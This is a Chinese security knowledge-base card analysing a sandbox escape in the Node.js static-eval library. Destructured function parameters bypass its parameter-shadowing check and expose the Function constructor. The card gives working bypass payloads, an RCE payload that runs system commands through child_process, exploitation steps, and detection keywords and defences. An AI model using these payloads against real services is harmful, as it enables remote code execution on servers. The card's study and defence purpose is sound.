---
id: binary-pwn-sandbox-escape-static-eval-destructuring-param-constructor
title: static-eval 沙箱逃逸：函数参数用解构对象模式 ObjectPattern 绕过“参数同名变量置 null”检查，借已定义变量（book）拿 constructor → Function 构造器执行任意 JS
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: static-eval-objectpattern-destructuring-function-constructor-bypass
tags:
- sandbox-escape
- nodejs
- javascript
- static-eval
- esprima
- ast
- destructuring
- function-constructor
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1351
  verified_at: '2026-12-17T08:13:03+08:00'
  notes: 已对照原文全文与 2 张图片核对：node eval.js 输出 process.env（YARN_VERSION 1.12.3、NODE_VERSION 11.3.0 等）、esprima AST params[0].type=ObjectPattern、旧洞 1/2 的修复代码（typeof obj == function 拒函数属性；node.params 只对 Identifier 置 null）、完整 payload 与经 jsonpath 表达式过滤器时 @ 包装函数定义期报错导致未打通，均与原文/截图一致；修正卡片 PoC 两处漏点号（""sub.constructor → "".sub.constructor）；原文未给 static-eval 具体受影响版本号（仅 2019-02-15 发修复版），未设 affected_versions 正确；无 CVE；无 sources/source_url/原文链接；未执行原文 payload
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-static-eval-destructuring-param-constructor/
draft: false
kb_aliases:
- static-eval 沙箱逃逸
- static-eval bypass
- static-eval ObjectPattern
- 函数参数解构绕过沙箱
- jsonpath static-eval RCE
- Function constructor sandbox escape
---

## 一句话结论

static-eval（用 esprima 把表达式解析成 AST 后静态求值）在修完「函数对象 constructor 访问」和「匿名函数体不检查」两个旧洞后，对函数参数做“同名变量置 null”的防御；但该防御只处理 `Identifier` 类型的参数名——用 ES6 解构参数 `({book})` 时参数节点是 `ObjectPattern`，同名外部变量不会被置 null，于是 `(function({book}){return book.constructor})({book:"".sub})(payload)()` 可以拿到 `Function` 构造器并执行任意 JS，在 Node 里经 `process.mainModule.constructor._load("child_process")` 即可 RCE。

## 原理

- **背景**：某站点让用户输入表达式过滤数据（如 `book.price > 100`、`true`/`false` 控制显示、`(1+1).toString()==="2"` 为 true），后端把表达式交给类似 eval 的静态求值库。复杂表达式报“非法”，说明不是裸 eval 而是 JS 表达式沙箱；据错误日志判断是 static-eval（esprima 解析为 AST，只对允许的节点求值）。
- **旧洞 1（已修）——函数对象 constructor**：`"".sub.constructor("console.log(process.env)")()`。`"".sub` 是函数对象，`.constructor` 即 `Function` 构造器，`Function(code)` 返回新函数再 `()` 调用。修复是 MemberExpression 检查 `typeof obj == 'function'` 时回 FAIL，禁止访问函数对象属性（`if ((obj === FAIL) || (typeof obj == 'function')) return FAIL;`）。
- **旧洞 2（已修）——匿名函数体**：`(function(){console.log(process.env)})()`，沙箱允许创建匿名函数却没检查函数体（直接交给 Function constructor）。修复为分析函数体并新增参数防御：遍历 `node.params`，对 `key.type == 'Identifier'` 的参数名执行 `vars[key.name] = null`（防止 `(function(book){return book.constructor})("".sub)` 这种用参数遮蔽外部变量再取 constructor）。
- **漏洞点**：置 null 的循环只认 `Identifier`。ES6 解构参数 `function f({book}){}` 在 esprima AST 中参数节点类型是 `ObjectPattern`，`key.type == 'Identifier'` 不成立 → 被跳过，`vars` 里的 `book` 仍是调用方传入的初始值（一个对象）。
- **为什么成立**：static-eval 在**定义函数时**做静态检查，此时 `book` 是对象（文档数据，非 function），`book.constructor` 合法、允许访问；**调用时** `({book:"".sub})` 把函数对象经解构赋给参数 `book`，运行时 `book.constructor` 就是 `Function` 构造器。检查期与运行期的类型不一致被解构参数放大。
- **完整 payload**：
  `(function({book}){return book.constructor})({book:"".sub})("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()`
  —— constructor 里用不了 `require`，用 `global.process.mainModule.constructor._load` 等价调用；`execSync("id")` 执行系统命令。
- **必要条件**：变量表里要有一个已赋值的同名变量，类型是对象/字符串/数字/数组（都有 `constructor`）；站点本身有 `book` 变量，天然满足。原文在本地最新版 static-eval 测试成功。
- **为什么在目标站点没打成**：站点经 jsonpath 的表达式过滤器（`$..book[?(@.price < 10)]`）调 static-eval。jsonpath 为了让 `@` 成为合法变量名改了 esprima（aesprim）；static-eval 会把匿名函数包进一个以已定义变量为参数的包装函数（直接调 Function 构造器），jsonpath 场景下这个包装函数要接收名为 `@` 的参数，在定义期就抛错——表达式过滤器里任何函数（良性/恶意）都会失败（库自身 bug），绕过在该站点不可用。

## 触发条件

- 服务端用 static-eval（2019-02 之前、未修复 ObjectPattern 的版本）对用户可控表达式求值；变量表里有已赋值的对象/字符串/数字/数组型同名变量（如 `book`）。
- 沙箱允许函数表达式与 ES6 解构参数（esprima 默认支持）。
- 不是经 jsonpath 的 `@` 表达式过滤器调用（否则被包装函数 `@` 参数在定义期挡住）。

## 利用步骤

1. 判断后端：输入 `(1+1).toString()==="2"`（true）与 `book.price > 100` 验证表达式被 JS 引擎求值；输入复杂语句报非法 → 是 AST 表达式沙箱。
2. 识别库：看报错栈/日志判断是 static-eval。
3. 本地验证旧洞：`"".sub.constructor("console.log(process.env)")()`（新版已修，返回 FAIL）。
4. 用解构参数绕过参数置 null：`(function({book}){return book.constructor})({book:"".sub})` 返回 Function 构造器。
5. 追加 payload 与 `()` 执行：`(function({book}){return book.constructor})({book:"".sub})("<code>")()`。
6. 代码里用 `global.process.mainModule.constructor._load("child_process").execSync("id").toString()` 执行命令并回显。

## PoC

```javascript
// 旧洞 1：直接访问函数对象 constructor
"".sub.constructor("console.log(process.env)")()
// 旧洞 2：匿名函数体不检查
(function(){console.log(process.env)})()
// 新绕过：解构参数是 ObjectPattern，不会被置 null
(function({book}){return book.constructor})({book:"".sub})("<code>")()
// RCE
(function({book}){return book.constructor})({book:"".sub})("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
```

```text
# 原文本地 node 测试（旧洞 1）
$ node eval.js '"".sub.constructor("console.log(process.env)")()'
{ YARN_VERSION: '1.12.3', HOSTNAME: '6a8d4feaa054', PWD: '/', HOME: '/root',
  NODE_VERSION: '11.3.0', TERM: 'xterm', SHLVL: '1',
  PATH: '/usr/local/sbin:/usr/local/bin:/usr/sbin:/bin', _: '/usr/local/bin/node' }
```

```text
# esprima AST：解构参数节点类型不是 Identifier
"params": [ { "type": "ObjectPattern", "properties": [ ... ] } ]
```

## 变体与关联

- 变体：其他“只处理 `Identifier` 节点”的 AST 防御同样会被解构参数、默认值（AssignmentPattern）、RestElement 等参数模式绕过。
- 关联：[[binary-pwn-sandbox-escape-nodejs-eval-char-ast-filter-with-consolelog-eval]]（AST 黑名单 + `with(console)` 的同类 JS eval 沙箱绕过）、[[binary-pwn-sandbox-escape-nodejs-vm-constructor-constructor]]、[[binary-pwn-sandbox-escape-sandboxjs-asyncfunction-constructor-cve-2026-23830]]、[[binary-pwn-sandbox-escape-safer-eval-clearimmediate-constructor-process]]（均最终落到 Function constructor / 宿主 process）。
- 边界：static-eval 2019-02 已发修复版本；经 jsonpath 表达式过滤器时被 `@` 包装的 Function 定义期报错挡住；变量表里没有同名可 constructor 的变量时无法触发。

## 检测与防御

- 检测：用户表达式里出现 `function`、`=>`、`constructor`、`mainModule`、`child_process`、`__proto__` 等；AST 统计出现 ObjectPattern/ArrowFunctionExpression 等非预期节点类型；报错栈含 static-eval/esprima。
- 防御：不要把 static-eval 当安全沙箱（作者在 README 加了免责声明）；升级修复版本；表达式求值用隔离的运行环境（isolated-vm 等）或白名单 DSL；AST 检查必须覆盖全部参数模式节点（解构/Rest/默认值），只处理 `Identifier` 等于没防。
